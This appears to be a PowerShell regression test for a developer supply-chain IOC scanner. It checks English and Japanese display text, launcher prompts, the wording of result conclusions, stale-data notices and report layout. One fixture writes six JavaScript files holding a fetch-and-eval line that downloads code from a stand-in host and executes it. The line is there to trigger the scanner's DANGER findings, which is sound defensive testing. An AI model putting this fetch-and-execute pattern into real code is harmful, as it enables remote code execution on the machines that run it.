[CmdletBinding()]
param()

# Standard and detailed display, display language, TXT quick summary and launcher
# text regressions. Only repository-local synthetic folders are scanned. The
# scanner runs inside this process so that Japanese text and colors are read from
# the information stream, independent of the console code page. This file is ASCII.

$ErrorActionPreference = 'Stop'
$repoRoot = Split-Path -Parent $PSScriptRoot
$scanner = Join-Path $repoRoot 'Scan-DevSupplyChain.ps1'
$launcher = Join-Path $repoRoot 'run-checker.bat'
$script:assertions = 0
function Assert-Display {
    param([bool]$Condition, [string]$Message)
    $script:assertions++
    if (-not $Condition) { throw $Message }
}

$artifactRoot = Join-Path $repoRoot ('reports\standard-display-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $artifactRoot -ErrorAction Stop | Out-Null
function Write-DisplayFixture {
    param([string]$Relative, [string]$Text)
    $path = Join-Path $artifactRoot $Relative
    $parent = Split-Path -Parent $path
    if (-not (Test-Path -LiteralPath $parent -PathType Container)) { New-Item -ItemType Directory -Path $parent -Force | Out-Null }
    [IO.File]::WriteAllText($path, $Text, (New-Object Text.UTF8Encoding($false)))
}

$japanesePattern = '[\u3040-\u30ff\u4e00-\u9fff]'
$savedLanguage = $env:DEV_SUPPLYCHAIN_CHECKER_LANG
try {
    # Encoding: Windows PowerShell 5.1 needs the BOM to read Japanese text.
    $bytes = [IO.File]::ReadAllBytes($scanner)
    Assert-Display ($bytes[0] -eq 0xEF -and $bytes[1] -eq 0xBB -and $bytes[2] -eq 0xBF) 'The scanner lost its UTF-8 BOM.'
    Assert-Display (@([IO.File]::ReadAllBytes($launcher) | Where-Object { $_ -gt 127 }).Count -eq 0) 'The launcher contains non-ASCII bytes.'

    # Load function definitions only; no scan starts here.
    $tokens = $null; $errors = $null
    $ast = [Management.Automation.Language.Parser]::ParseFile($scanner, [ref]$tokens, [ref]$errors)
    Assert-Display (@($errors).Count -eq 0) 'Scanner parser failed.'
    $functions = @($ast.EndBlock.Statements | Where-Object { $_ -is [Management.Automation.Language.FunctionDefinitionAst] })
    . ([scriptblock]::Create([string]::Join([Environment]::NewLine, [string[]]@($functions | ForEach-Object { $_.Extent.Text }))))

    # Both languages define the same text with the same placeholders.
    $english = Get-UiTextTable -Language 'en'
    $japanese = Get-UiTextTable -Language 'ja'
    Assert-Display ([string]::Join(',', [string[]]@($english.Keys | Sort-Object)) -ceq [string]::Join(',', [string[]]@($japanese.Keys | Sort-Object))) 'Display languages define different text keys.'
    foreach ($key in $english.Keys) {
        $placeholders = @($english[$key], $japanese[$key] | ForEach-Object { [string]::Join(',', [string[]]@([regex]::Matches($_, '\{\d\}') | ForEach-Object { $_.Value } | Sort-Object -Unique)) })
        Assert-Display ($placeholders[0] -ceq $placeholders[1]) ('Placeholders differ between languages: ' + $key)
        Assert-Display ($english[$key] -notmatch $japanesePattern) ('English text contains Japanese: ' + $key)
    }

    # Every launcher text name exists and every goto/call target is defined once.
    $bat = [IO.File]::ReadAllText($launcher)
    $names = @([regex]::Matches($bat, '(?m)call :(?:Ja|Say|PromptFolder) ([A-Za-z][A-Za-z0-9]*)|call :Ask \w+ ([A-Za-z][A-Za-z0-9]*)|call :Ja \w+ (Ask[A-Za-z0-9]*)') | ForEach-Object { $_.Groups[1].Value + $_.Groups[2].Value + $_.Groups[3].Value } | Sort-Object -Unique)
    Assert-Display ($names.Count -ge 25) 'Launcher text names were not found.'
    foreach ($name in $names) {
        $block = Get-LauncherTextBlock -Name $name
        Assert-Display ($null -ne $block -and [string]::Join('', [string[]]@($block)) -match $japanesePattern) ('Launcher text has no Japanese block: ' + $name)
        Assert-Display ($name -notlike 'Ask*' -or (@($block).Count -eq 1 -and ([string]$block).EndsWith(':'))) ('Launcher question is not one line ending with a colon: ' + $name)
    }
    $labels = @([regex]::Matches($bat, '(?m)^:([A-Za-z]\w*)') | ForEach-Object { $_.Groups[1].Value })
    Assert-Display ($labels.Count -eq @($labels | Sort-Object -Unique).Count) 'The launcher defines a label twice.'
    foreach ($target in @([regex]::Matches($bat, '(?i)(?:goto |call :)([A-Za-z]\w*)') | ForEach-Object { $_.Groups[1].Value } | Sort-Object -Unique)) {
        Assert-Display ($labels -contains $target) ('The launcher jumps to a missing label: ' + $target)
    }

    # Every text ends with a line break; cmd.exe prints the input field itself.
    Assert-Display ($bat -match '(?m)^set /p "%~1=> "\r?$' -and $bat -notmatch '(?m)^set /p "%~1="') 'The launcher does not print its own input field.'
    $env:DEV_SUPPLYCHAIN_CHECKER_LANG = 'ja'
    foreach ($name in @('AskMode', 'UnknownSelection')) {
        $record = @(& $scanner -LauncherText $name 6>&1)
        Assert-Display ($LASTEXITCODE -eq 0 -and $record.Count -eq 1 -and -not [bool]$record[0].MessageData.NoNewLine) ('Launcher text line break is wrong: ' + $name)
    }
    $record = @(& $scanner -LauncherText 'Traversal,AskTraversal' 6>&1)
    Assert-Display ($LASTEXITCODE -eq 0 -and $record.Count -gt 2 -and [string]$record[-1] -ceq (Get-LauncherTextBlock -Name 'AskTraversal')) 'A block and its prompt were not printed together.'
    $record = @(& $scanner -LauncherText 'Menu,Unknown' 6>&1)
    Assert-Display ($LASTEXITCODE -eq 1 -and $record.Count -eq 0) 'An unknown launcher text name printed output.'
    $env:DEV_SUPPLYCHAIN_CHECKER_LANG = 'en'
    $record = @(& $scanner -LauncherText 'Menu' 6>&1)
    Assert-Display ($LASTEXITCODE -eq 1 -and $record.Count -eq 0) 'The launcher would not fall back to its English text.'
    $global:LASTEXITCODE = 0

    foreach ($pair in [regex]::Matches($bat, '(?m)^call :Ja \w+ (Ask\w+)\r?$')) {
        $following = [regex]::Match($bat.Substring($pair.Index), '(?m)^call :(?:Ask \w+|PromptFolder) (\w+)').Groups[1].Value
        Assert-Display ($following -ceq $pair.Groups[1].Value) ('A printed prompt is not the next question: ' + $pair.Value)
    }

    # Conclusions never present an unfinished scan as a clean one.
    foreach ($language in @('en', 'ja')) {
        $none = [ordered]@{ danger=0; warn=0; caution=0; info=0; ok=0 }
        $clean = Get-ResultOverview -Language $language -Summary $none -Overall 'OK' -CoverageSummary @{ completionStatus='complete'; executionStatus='completed' }
        Assert-Display ($clean.conclusion.Contains((Get-UiText -Key 'conclusion.OK' -Language $language)) -and $clean.level -eq 'OK') ($language + ': clean conclusion changed.')
        foreach ($state in @(@('incomplete-critical','completed','conclusion.OKincomplete'), @('incomplete-critical','interrupted','conclusion.interrupted'), @('partial-non-critical','completed','suffix.partial'), @('error','error','conclusion.error'))) {
            $view = Get-ResultOverview -Language $language -Summary $none -Overall 'OK' -CoverageSummary @{ completionStatus=$state[0]; executionStatus=$state[1] }
            Assert-Display ($view.conclusion.Contains((Get-UiText -Key $state[2] -Language $language))) ($language + ': conclusion hides the state ' + $state[0] + '/' + $state[1])
            Assert-Display ($state[0] -eq 'partial-non-critical' -or -not $view.conclusion.Contains((Get-UiText -Key 'conclusion.OK' -Language $language))) ($language + ': unfinished scan was presented as clean: ' + $state[0])
            Assert-Display (-not ([string]::Join('', $view.next)).Contains((Get-UiText -Key 'next.none' -Language $language))) ($language + ': unfinished scan has no next step: ' + $state[0])
        }
        # Out-of-date data is one notice, not a WARN item to review.
        $stale = [ordered]@{ count=7; reviewed='2026-11-01' }
        $notice = Get-UiText -Key 'suffix.stale' -Language $language -Values @(7, '2026-11-01')
        foreach ($state in @(@(7,0,'complete','OK','conclusion.OK'), @(9,0,'complete','WARN','conclusion.WARN'), @(7,1,'complete','WARN','conclusion.CAUTION'), @(7,0,'incomplete-critical','WARN','conclusion.OKincomplete'))) {
            $counted = [ordered]@{ danger=0; warn=$state[0]; caution=$state[1]; info=0; ok=1 }
            $view = Get-ResultOverview -Language $language -Summary $counted -Overall 'WARN' -CoverageSummary @{ completionStatus=$state[2]; executionStatus='completed' } -StaleData $stale
            $expected = Get-UiText -Key $state[4] -Language $language -Values @($(if ($state[4] -eq 'conclusion.WARN') { 2 } else { 1 }))
            Assert-Display ($view.conclusion.Contains($expected) -and $view.conclusion.Contains($notice) -and $view.level -eq 'WARN') ($language + ': out-of-date data gives the wrong result line: ' + $state[4])
            Assert-Display ([string]::Join('', $view.next).Contains('/releases') -and -not [string]::Join('', $view.next).Contains((Get-UiText -Key 'next.none' -Language $language))) ($language + ': out-of-date data has no update step: ' + $state[4])
        }
        $danger = [ordered]@{ danger=2; warn=1; caution=0; info=0; ok=0 }
        $both = Get-ResultOverview -Language $language -Summary $danger -Overall 'DANGER' -CoverageSummary @{ completionStatus='incomplete-critical'; executionStatus='completed' }
        Assert-Display ($both.level -eq 'DANGER' -and $both.conclusion.Contains((Get-UiText -Key 'suffix.incomplete' -Language $language))) ($language + ': DANGER conclusion hides incomplete coverage.')
    }
    # The manual chapters named on screen exist.
    foreach ($manual in @(@('ja','docs/user-manual-ja.md'), @('en','docs/user-manual-en.md'))) {
        $headings = @([IO.File]::ReadAllLines((Join-Path $repoRoot $manual[1])) | Where-Object { $_ -match '^## ' } | ForEach-Object { $_.Substring(3).Trim() })
        foreach ($key in @('next.dangerManual', 'next.resultManual')) {
            $chapter = [regex]::Match((Get-UiText -Key $key -Language $manual[0]), '\d+\. [^"\u300d]+').Value
            Assert-Display ($headings -ccontains $chapter) ('Manual chapter not found: ' + $manual[1] + ' ' + $key)
        }
    }

    # Six fetch-and-execute files give more DANGER items than the screen lists.
    $fetch = 'fe' + 'tch("https://example.invalid/payload").then(x=>x.text()).then(code=>' + 'ev' + 'al(code));'
    foreach ($index in 1..6) { Write-DisplayFixture ('danger\src\file' + $index + '.js') $fetch }
    Write-DisplayFixture 'danger\package.json' '{"name":"synthetic-display","version":"1.0.0"}'
    Write-DisplayFixture 'clean\sample.js' 'console.log("synthetic display sample");'

    function Invoke-DisplayScan {
        param([string]$Name, [string]$Target, [string]$Language, [hashtable]$Extra = @{}, [string]$Script = $scanner)
        $env:DEV_SUPPLYCHAIN_CHECKER_LANG = $Language
        $json = Join-Path $artifactRoot ($Name + '.json'); $txt = Join-Path $artifactRoot ($Name + '.txt')
        $records = @(& $Script -Path (Join-Path $artifactRoot $Target) -Checks Recommended -JsonOut $json -TextOut $txt @Extra 6>&1)
        $code = $LASTEXITCODE; $global:LASTEXITCODE = 0
        return [pscustomobject]@{
            Code = $code; Records = $records
            Output = [string]::Join("`n", [string[]]@($records | ForEach-Object { [string]$_ }))
            Report = [IO.File]::ReadAllText($json, [Text.Encoding]::UTF8) | ConvertFrom-Json
            Text = [IO.File]::ReadAllText($txt, [Text.Encoding]::UTF8)
        }
    }
    function Get-StaleCount {
        # The shipped data itself goes out of date, so expectations allow for it.
        param($Scan)
        return @($Scan.Report.findings | Where-Object { Test-StaleDataFinding -Finding $_ }).Count
    }
    function Get-ColoredText {
        param($Scan, [string]$Color)
        return @($Scan.Records | Where-Object { $_.MessageData -is [Management.Automation.HostInformationMessage] -and [string]$_.MessageData.ForegroundColor -eq $Color } | ForEach-Object { [string]$_ })
    }

    $scans = @{}
    foreach ($language in @('en', 'ja')) {
        $scan = Invoke-DisplayScan -Name ('danger-' + $language) -Target 'danger' -Language $language
        $scans[$language] = $scan
        Assert-Display ($scan.Code -eq 2 -and [int]$scan.Report.summary.danger -ge 6) ($language + ': synthetic DANGER fixture changed. exit=' + $scan.Code)
        Assert-Display ($scan.Output -notmatch 'Phase \d+/|progress: stage=|Finding types:|OverallResult:') ($language + ': technical lines appear in the standard display.')
        Assert-Display (($scan.Output -match $japanesePattern) -eq ($language -eq 'ja')) ($language + ': wrong display language.')
        $codeKind = Get-UiText -Key 'kind.line' -Language $language -Values @((Get-UiText -Key 'kind.code' -Language $language))
        Assert-Display (@($scan.Records | Where-Object { [string]$_ -ceq $codeKind }).Count -eq 1) ($language + ': a file kind was not shown exactly once.')
        Assert-Display ([regex]::Matches($scan.Output, '(?m)^  \d\. \[DANGER\]').Count -eq 5) ($language + ': the screen does not list five items.')
        $rest = Get-UiText -Key 'label.rest' -Language $language -Values @(([int]$scan.Report.summary.danger - 5), ([int]$scan.Report.summary.warn - (Get-StaleCount $scan)), $scan.Report.summary.caution)
        Assert-Display ($scan.Output.Contains($rest)) ($language + ': unlisted finding counts are missing.')
        Assert-Display ($scan.Output.Contains((Get-UiText -Key 'next.keep' -Language $language)) -and $scan.Output -match '(?m)^TXT:  \S') ($language + ': next steps or report path missing.')
        $red = @(Get-ColoredText $scan 'Red')
        Assert-Display ($red.Count -eq 7 -and $red[0].Contains((Get-UiText -Key 'conclusion.DANGER' -Language $language -Values @($scan.Report.summary.danger)))) ($language + ': DANGER lines are not red. count=' + $red.Count)

        # TXT: summary first, then the unchanged English report.
        $lines = @($scan.Text -split "`r?`n")
        Assert-Display ($lines[0] -ceq (Get-UiText -Key 'txt.header' -Language $language)) ($language + ': TXT does not start with the summary.')
        $reportStart = [Array]::IndexOf([string[]]$lines, 'Dev Supply Chain IOC Checker Report')
        Assert-Display ($reportStart -gt 0 -and $lines[$reportStart + 1] -like 'Version: *' -and [Array]::IndexOf([string[]]$lines, '[FINDINGS]') -gt $reportStart) ($language + ': the existing TXT report was moved or lost.')
        Assert-Display (@($lines[0..($reportStart - 1)] | Where-Object { $_ -match '^  \d+\. \[DANGER\]' }).Count -eq [int]$scan.Report.summary.danger) ($language + ': the TXT action list misses DANGER items.')
        Assert-Display ([string]::Join("`n", $lines[$reportStart..($lines.Count - 1)]) -notmatch $japanesePattern) ($language + ': Japanese text reached the technical TXT report.')
    }
    $findingText = @('en', 'ja' | ForEach-Object { [string]::Join("`n", [string[]]@($scans[$_].Report.findings | ForEach-Object { $_.severity + '|' + $_.category + '|' + $_.title + '|' + $_.path + '|' + $_.evidence + '|' + $_.recommendation })) })
    Assert-Display ($findingText[0] -ceq $findingText[1] -and $findingText[1] -notmatch $japanesePattern) 'JSON findings depend on the display language.'

    # -NoColor removes colors; a clean result is not reported as proof of safety.
    $plain = Invoke-DisplayScan -Name 'danger-plain' -Target 'danger' -Language 'en' -Extra @{ NoColor=$true }
    Assert-Display (@(Get-ColoredText $plain 'Red').Count -eq 0 -and $plain.Output -match '\[DANGER\]') '-NoColor did not remove colors.'
    $clean = Invoke-DisplayScan -Name 'clean-ja' -Target 'clean' -Language 'ja'
    Assert-Display ($clean.Report.scanStats.filesScanned -eq 1 -and $clean.Output -notmatch '(?m)^  \d\. \[DANGER\]') 'The clean fixture listed DANGER.'

    # A copy whose shipped data was last reviewed 60 days ago. Files are copied as
    # bytes so that the scanner keeps its BOM; only the review dates are edited.
    $dist = Join-Path $artifactRoot 'stale-dist'
    foreach ($folder in @('iocs', 'tests\samples')) { New-Item -ItemType Directory -Path (Join-Path $dist $folder) -Force | Out-Null }
    foreach ($relative in @('Scan-DevSupplyChain.ps1', 'run-checker.bat', 'README.md', 'tests\samples\manifest.json', 'tests\samples\README.md')) { Copy-Item -LiteralPath (Join-Path $repoRoot $relative) -Destination (Join-Path $dist $relative) }
    $oldDate = (Get-Date).AddDays(-60).ToString('yyyy-MM-dd')
    foreach ($ioc in Get-ChildItem -LiteralPath (Join-Path $repoRoot 'iocs') -Filter '*.json' -File) {
        $text = [IO.File]::ReadAllText($ioc.FullName) -replace '("(?:lastUpdated|lastReviewed)"\s*:\s*)"\d{4}-\d{2}-\d{2}"', ('$1"' + $oldDate + '"')
        Write-DisplayFixture ('stale-dist\iocs\' + $ioc.Name) $text
    }
    $staleScanner = Join-Path $dist 'Scan-DevSupplyChain.ps1'
    foreach ($language in @('en', 'ja')) {
        $old = Invoke-DisplayScan -Name ('stale-clean-' + $language) -Target 'clean' -Language $language -Script $staleScanner
        $staleCount = Get-StaleCount $old
        Assert-Display ($old.Code -eq 1 -and $staleCount -eq 7 -and [int]$old.Report.iocData.staleCount -eq 7 -and [string]$old.Report.overallResult -eq 'WARN') ($language + ': reports or exit code hide out-of-date data. exit=' + $old.Code + ' count=' + $staleCount)
        Assert-Display ([int]$old.Report.summary.warn -eq 7) ($language + ': the clean fixture has other WARN findings: ' + $old.Report.summary.warn)
        $notice = Get-UiText -Key 'suffix.stale' -Language $language -Values @(7, $oldDate)
        $head = $old.Text.Substring(0, $old.Text.IndexOf('Dev Supply Chain IOC Checker Report'))
        foreach ($view in @($old.Output, $head)) {
            Assert-Display ($view.Contains($notice) -and $view.Contains((Get-UiText -Key 'conclusion.OK' -Language $language)) -and $view.Contains('/releases')) ($language + ': out-of-date data notice is missing.')
            Assert-Display ($view -notmatch '(?m)^  \d+\. \[') ($language + ': out-of-date data is listed as an item to review.')
        }
        Assert-Display ($old.Text.Contains('IOC_DATA_STALE')) ($language + ': the technical TXT report lost the out-of-date data findings.')
    }
    $old = Invoke-DisplayScan -Name 'stale-danger-en' -Target 'danger' -Language 'en' -Script $staleScanner
    $rest = Get-UiText -Key 'label.rest' -Language 'en' -Values @(([int]$old.Report.summary.danger - 5), ([int]$old.Report.summary.warn - 7), $old.Report.summary.caution)
    Assert-Display ($old.Code -eq 2 -and $old.Output.Contains($rest) -and $old.Output.Contains('out of date (7 item(s)')) 'Out-of-date data changed the DANGER result.'

    # The detailed display stays English even when the display language is Japanese.
    $detail = Invoke-DisplayScan -Name 'detail-ja' -Target 'danger' -Language 'ja' -Extra @{ VerboseProgress=$true }
    foreach ($expected in @('Phase 1/', 'OverallResult: DANGER', 'Finding types:', 'Findings by severity: DANGER=', 'progress: stage=root-complete')) {
        Assert-Display ($detail.Output.Contains($expected)) ('Detailed display lost: ' + $expected)
    }
    Assert-Display ($detail.Output -notmatch $japanesePattern) 'The detailed display is not English.'

    # -Quiet prints nothing.
    $quiet = Invoke-DisplayScan -Name 'quiet-ja' -Target 'danger' -Language 'ja' -Extra @{ Quiet=$true }
    Assert-Display ($quiet.Records.Count -eq 0) '-Quiet printed output.'
}
finally { $env:DEV_SUPPLYCHAIN_CHECKER_LANG = $savedLanguage }

Write-Host ('Standard display regressions passed: {0} assertions. Artifacts: {1}' -f $script:assertions, $artifactRoot)
